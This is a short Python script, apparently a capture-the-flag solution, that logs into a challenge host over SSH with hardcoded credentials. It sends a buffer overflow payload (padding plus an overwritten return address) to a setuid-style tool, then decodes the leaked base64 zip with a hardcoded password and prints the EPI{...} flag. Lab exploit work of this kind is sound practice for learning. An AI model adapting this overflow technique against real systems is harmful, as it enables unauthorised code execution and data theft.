import paramiko
import sys
import re
import zipfile
import base64

def connect_ssh(port):
    client = paramiko.SSHClient()
    client.set_missing_host_key_policy(paramiko.AutoAddPolicy())
    client.connect(
        "ecorp.cyber.epitest.eu",
        port,
        "intern",
        "EC0rp1sGr34t"
    )
    return client


def main():
    client = connect_ssh(int(sys.argv[1]))
    stdin, stdout, stderr = client.exec_command("/mnt/dev/tool-handler")
    stdin.write(b'A'*240 + b'\xa6\x11\x40\x00\x00\x00\x00\x00' + b"\n")
    stdin.flush()
    stdin.write("exit\n")
    stdin.flush()
    stdin.channel.shutdown_write()
    result = stdout.read().decode('utf-8')
    base64_data = re.search(r"\$\[Enter program\] >\s*([A-Za-z0-9+/=\s]+)\s*\$\[Enter program\] >", result).group(1).strip().replace("\n", "")
    with open("secret-manual.zip", "wb") as f:
        f.write(base64.b64decode(base64_data))

    with zipfile.ZipFile("secret-manual.zip", "r") as z:
        first_file = z.namelist()[0]
        with z.open(first_file, pwd=b"Th1s_is_one_hell_of_a_P4ssw0rd") as f:
            secret_manual = f.read().decode('utf-8')
    
    match = re.search(r"EPI\{[^}]+\}", secret_manual)
    if (match):
        print(match.group(0))

if __name__ == "__main__":
    main()